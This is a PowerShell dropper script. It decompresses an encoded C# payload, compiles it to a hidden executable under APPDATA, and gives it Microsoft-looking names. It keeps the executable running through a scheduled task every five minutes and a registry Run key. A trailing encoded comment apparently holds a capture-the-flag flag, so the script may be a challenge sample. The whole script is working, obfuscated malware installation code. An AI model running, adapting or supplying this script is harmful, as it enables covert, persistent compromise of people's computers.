$compressed = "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"

$data = [Convert]::FromBase64String($compressed)
$ms = New-Object System.IO.MemoryStream($data, $false)
$cs = New-Object System.IO.Compression.GZipStream($ms, [System.IO.Compression.CompressionMode]::Decompress)
$sr = New-Object System.IO.StreamReader($cs)
$code = $sr.ReadToEnd()
$targetDir = "$env:APPDATA\Microsoft\Windows\Templates" 
$targetExe = "$targetDir\WinHostServices.exe"

if (!(Test-Path $targetDir)) { New-Item -Path $targetDir -ItemType Directory -Force }


$cp = New-Object System.CodeDom.Compiler.CompilerParameters
$cp.GenerateExecutable = $true
$cp.OutputAssembly = "$env:APPDATA\Microsoft\Windows\Templates\WinHostServices.exe"
$cp.CompilerOptions = "/target:winexe /optimize"

$cp.ReferencedAssemblies.Add("System.dll")
$cp.ReferencedAssemblies.Add("System.Core.dll")
$cp.ReferencedAssemblies.Add("System.Net.dll")
$cp.ReferencedAssemblies.Add("System.Runtime.dll") 

$provider = New-Object Microsoft.CSharp.CSharpCodeProvider
$result = $provider.CompileAssemblyFromSource($cp, $code)
Write-Output $result
$taskName = "MicrosoftWinHostUpdate"
$exePath = "$env:APPDATA\Microsoft\Windows\Templates\WinHostServices.exe"

if (!(schtasks /query /tn "$taskName" 2>$null)) {
    schtasks /create /tn "$taskName" /tr "$exePath" /sc minute /mo 5 /f
}
$runKey = "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run"
$name = "WindowsHostData"
if (!(Get-ItemProperty -Path $runKey -Name $name -ErrorAction SilentlyContinue)) {
    Set-ItemProperty -Path $runKey -Name $name -Value $targetExe
}

Add-Type -TypeDefinition $code -Language CSharp

#YmV6dW1oYWNre2NzYjY0Z3VuemlwaXN3YXl0b3Bhc3N9